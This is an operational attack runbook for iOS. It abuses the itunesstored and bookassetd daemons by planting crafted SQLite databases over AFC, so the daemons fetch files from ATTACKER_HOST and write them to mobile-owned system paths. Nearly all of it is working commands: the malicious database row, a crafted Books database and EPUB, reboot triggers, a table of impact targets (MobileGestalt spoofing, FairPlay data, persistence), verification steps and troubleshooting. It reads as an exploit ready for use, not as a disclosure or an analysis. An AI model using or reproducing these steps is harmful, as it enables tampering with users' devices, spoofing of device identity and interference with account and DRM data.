## Preconditions

| Item | Requirement |
|---|---|
| Target | iOS device, physical or IPSW-derived image; tested up to iOS 26.2b1 (iPhone 12 / iOS 26.0.1) |
| Access | AFC-level file copy (USB via 3uTools, i4.cn, `afcclient`, `pymobiledevice3 afc`) into `/var/mobile/Media/Downloads/` and `/var/mobile/Media/Books/`, or any earlier foothold with the same write access |
| Privileges | None — the daemons perform the privileged write on the attacker's behalf |
| Jailbreak | Not required |
| Host | HTTP server reachable from the device (device on same network or tunnelled) |
| Session control | Ability to reboot the device repeatedly so each daemon re-reads its database |
| Intel | Books SystemGroup UUID (Stage 1 destination container) |
| Limits | Writes succeed only to `mobile`-owned paths inside `/private/var/`; root-owned targets fail |

## Stage 0 — Prepare the host and locate the Books container

**When to use:** before any payload is written; you need the destination container path and a live host endpoint.

1. Start the file server on the host so the device can fetch payloads.

```bash
mkdir -p /tmp/fileprovider && cd /tmp/fileprovider
python3 -m http.server 8080 --bind 0.0.0.0
```

2. Confirm the device can reach it (from any shell on the device).

```bash
curl -sI http://ATTACKER_HOST:8080/
```

3. Collect a syslog archive to extract the Books SystemGroup UUID.

```bash
pymobiledevice3 syslog collect logs.logarchive
```

4. Open `logs.logarchive` in Console.app and search for:

```
bookassetd [Database]: Store is at file:///private/var/containers/Shared/SystemGroup/<UUID>/Documents/BLDatabaseManager/BLDatabaseManager.sqlite
```

5. Record the UUID; substitute it for `<BOOKS_UUID>` everywhere below.

| Path used later | Value |
|---|---|
| Stage 1 target | `/private/var/containers/Shared/SystemGroup/<BOOKS_UUID>/Documents/BLDatabaseManager/BLDatabaseManager.sqlite` |
| Stage 1 source DB | `/var/mobile/Media/Downloads/downloads.28.sqlitedb` |
| Stage 2 source DB | `/var/mobile/Media/Books/BLDatabaseManager.sqlite` |

## Stage 1 — Abuse downloads.28.sqlitedb via itunesstored

**When to use:** you have AFC write access to `/var/mobile/Media/Downloads/` and want itunesstored to fetch and write an arbitrary `mobile`-owned file for you.

1. Pull the genuine database off the device; work on a copy so the schema matches the build exactly.

```bash
pymobiledevice3 afc pull /var/mobile/Media/Downloads/downloads.28.sqlitedb /tmp/work/downloads.28.sqlitedb
```

2. Inspect the asset table before touching anything — column names vary by build.

```bash
sqlite3 /tmp/work/downloads.28.sqlitedb ".tables"
sqlite3 /tmp/work/downloads.28.sqlitedb "PRAGMA table_info(asset);"
sqlite3 /tmp/work/downloads.28.sqlitedb "SELECT * FROM asset LIMIT 5;"
```

3. Identify the columns that carry the source URL and the destination path (typically `url` and `local_path`); confirm they exist before crafting the row.

```bash
sqlite3 /tmp/work/downloads.28.sqlitedb "SELECT name FROM pragma_table_info('asset') WHERE name LIKE '%url%' OR name LIKE '%path%' OR name LIKE '%file%';"
```

4. Insert the malicious row pointing at the Stage 1 target. Substitute the real column names and the primary key scheme from step 2.

```bash
sqlite3 /tmp/work/downloads.28.sqlitedb <<'SQL'
INSERT INTO asset (persistent_id, url, local_path) VALUES (
  '0000000000000000000000000000000000000000',
  'http://ATTACKER_HOST:8080/fileprovider.php?type=blmanager',
  '/private/var/containers/Shared/SystemGroup/BOOKS_UUID/Documents/BLDatabaseManager/BLDatabaseManager.sqlite'
);
SQL
```

5. Verify the row.

```bash
sqlite3 /tmp/work/downloads.28.sqlitedb "SELECT persistent_id, url, local_path FROM asset;"
```

6. Push the modified database back over AFC.

```bash
pymobiledevice3 afc push /tmp/work/downloads.28.sqlitedb /var/mobile/Media/Downloads/downloads.28.sqlitedb
```

7. Reboot so itunesstored reloads the database and performs the download.

```bash
pymobiledevice3 lockdown restart
```

8. Pull the target file and confirm it was replaced with host content.

```bash
pymobiledevice3 afc pull /private/var/containers/Shared/SystemGroup/BOOKS_UUID/Documents/BLDatabaseManager/BLDatabaseManager.sqlite /tmp/work/pulled.sqlite
sqlite3 /tmp/work/pulled.sqlite ".tables"
```

## Stage 2 — Build the attacker-controlled books database

**When to use:** Stage 1 landed; now the file you planted must be a valid Books database that bookassetd will trust and act on.

1. Create the database locally with the schema bookassetd expects. Inspect a legitimate one if available, otherwise start from the minimal set below.

```bash
sqlite3 /tmp/fileprovider/BLDatabaseManager.sqlite <<'SQL'
CREATE TABLE ZASSET (Z_PK INTEGER PRIMARY KEY, ZTITLE TEXT, ZPATH TEXT, ZBOOKMARK TEXT, ZKIND INTEGER);
CREATE TABLE ZBOOK (Z_PK INTEGER PRIMARY KEY, ZTITLE TEXT, ZPAGECOUNT INTEGER);
INSERT INTO ZASSET (ZTITLE, ZPATH, ZKIND) VALUES ('poc', 'file:///private/var/mobile/Library/FairPlay/poc.bin', 1);
SQL
```

2. Create the companion metadata plist that itunesstored/download bookkeeping expects.

```bash
cat > /tmp/fileprovider/iTunesMetadata.plist <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>itemName</key><string>poc</string>
  <key>downloadURL</key><string>http://ATTACKER_HOST:8080/fileprovider.php?type=epub</string>
  <key>container</key><string>Books</string>
</dict>
</plist>
EOF
```

3. Build a minimal but structurally valid EPUB archive.

```bash
cd /tmp/fileprovider
rm -rf epub && mkdir -p epub/META-INF && cd epub
printf 'application/epub+zip' > mimetype
printf '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>' > META-INF/container.xml
zip -X0 ../poc.epub mimetype
zip -Xr9D ../poc.epub META-INF
cd .. && ls -l poc.epub
```

4. Serve the payload via the URL referenced in the Stage 1 row.

```bash
cd /tmp/fileprovider
python3 -m http.server 8080 --bind 0.0.0.0
# request path used by the DB row:
#   http://ATTACKER_HOST:8080/fileprovider.php?type=blmanager
```

5. Verify the host logs show the device fetching the payload.

```bash
tail -f /tmp/fileprovider/server.log
```

## Stage 3 — Deliver the books database and trigger bookassetd

**When to use:** the crafted `BLDatabaseManager.sqlite` is hosted and the EPUB is ready.

1. Place the database where bookassetd will pick it up.

```bash
pymobiledevice3 afc push /tmp/fileprovider/BLDatabaseManager.sqlite /var/mobile/Media/Books/BLDatabaseManager.sqlite
```

2. Reboot so bookassetd re-reads the database.

```bash
pymobiledevice3 lockdown restart
```

3. Collect logs and look for the daemon's database path and any write errors.

```bash
pymobiledevice3 syslog collect logs.logarchive
# search for: itunesstored, bookassetd, BLDatabaseManager, FairPlay
```

4. Confirm the planted file landed and now holds attacker content.

```bash
pymobiledevice3 afc pull /private/var/mobile/Library/FairPlay/poc.bin /tmp/work/fairplay.out 2>&1 | tail -3
ls -l /tmp/work/fairplay.out
```

## Target selection for the write primitive

**When to use:** you know the write works and now want a target with impact; pick by ownership and consumer.

| Target | Path | Why it matters |
|---|---|---|
| MobileGestalt cache | `/private/var/containers/Shared/SystemGroup/.../Library/Caches/systemgroup.com.apple.mobilegestaltcache` | Spoofs device properties reported to servers |
| FairPlay store | `/private/var/mobile/Library/FairPlay/` | DRM/account-related mobile-owned data |
| Media tree | `/private/var/mobile/Media/` | Re-seedable input for other daemons |
| Books system group | `/private/var/containers/Shared/SystemGroup/<BOOKS_UUID>/` | Stage 1 landing zone, persistence |
| Root-owned paths | e.g. `/private/var/db/` | Out of reach — write fails, do not waste reboots |

1. Confirm the target is `mobile`-owned before relying on the primitive.

```bash
ls -lO /private/var/mobile/Library/FairPlay/
```

## Verification checklist

**When to use:** after every reboot cycle; never assume the write landed.

1. Pull the candidate target and compare it to the local payload byte-for-byte.

```bash
pymobiledevice3 afc pull "<TARGET_PATH>" /tmp/work/landed.bin
sha256sum /tmp/work/landed.bin /tmp/fileprovider/BLDatabaseManager.sqlite
```

2. Confirm the primitive survives a reboot.

```bash
pymobiledevice3 lockdown restart
pymobiledevice3 afc pull "<TARGET_PATH>" /tmp/work/landed2.bin
sha256sum /tmp/work/landed2.bin
```

3. Confirm the daemon, not you, produced the file — check ownership and timestamps.

```bash
ls -lO "<TARGET_PATH>"
```

## Troubleshooting

| Symptom | Likely cause / next action |
|---|---|
| Device never requests the URL | Row not committed (check `SELECT`), wrong URL host/port, or device on a different network — serve on LAN, verify with `curl` from the device |
| DB replaced but nothing downstream happens | Schema/table names mismatch the build — compare against a stock `BLDatabaseManager.sqlite` and adjust `ZASSET`/`ZBOOK` columns |
| Write fails, file unchanged | Target is root-owned or outside `mobile` ownership — pick another path from the target table |
| Daemon ignores the modified DB | Database version suffix differs (e.g. `downloads.28.sqlitedb` vs another index) — list `/var/mobile/Media/Downloads/` and match the file the daemon actually opens |
| Content lands but is not applied | Daemon validates the plist/EPUB — fix `mimetype` (stored, uncompressed) and `META-INF/container.xml` |
| USB transfer fails | AFC client mismatch or stale session — reconnect the device, retry with `pymobiledevice3 afc ls /` |
| `pymobiledevice3 lockdown restart` unsupported | Use `pymobiledevice3 diagnostics restart`, or power-cycle the device manually |
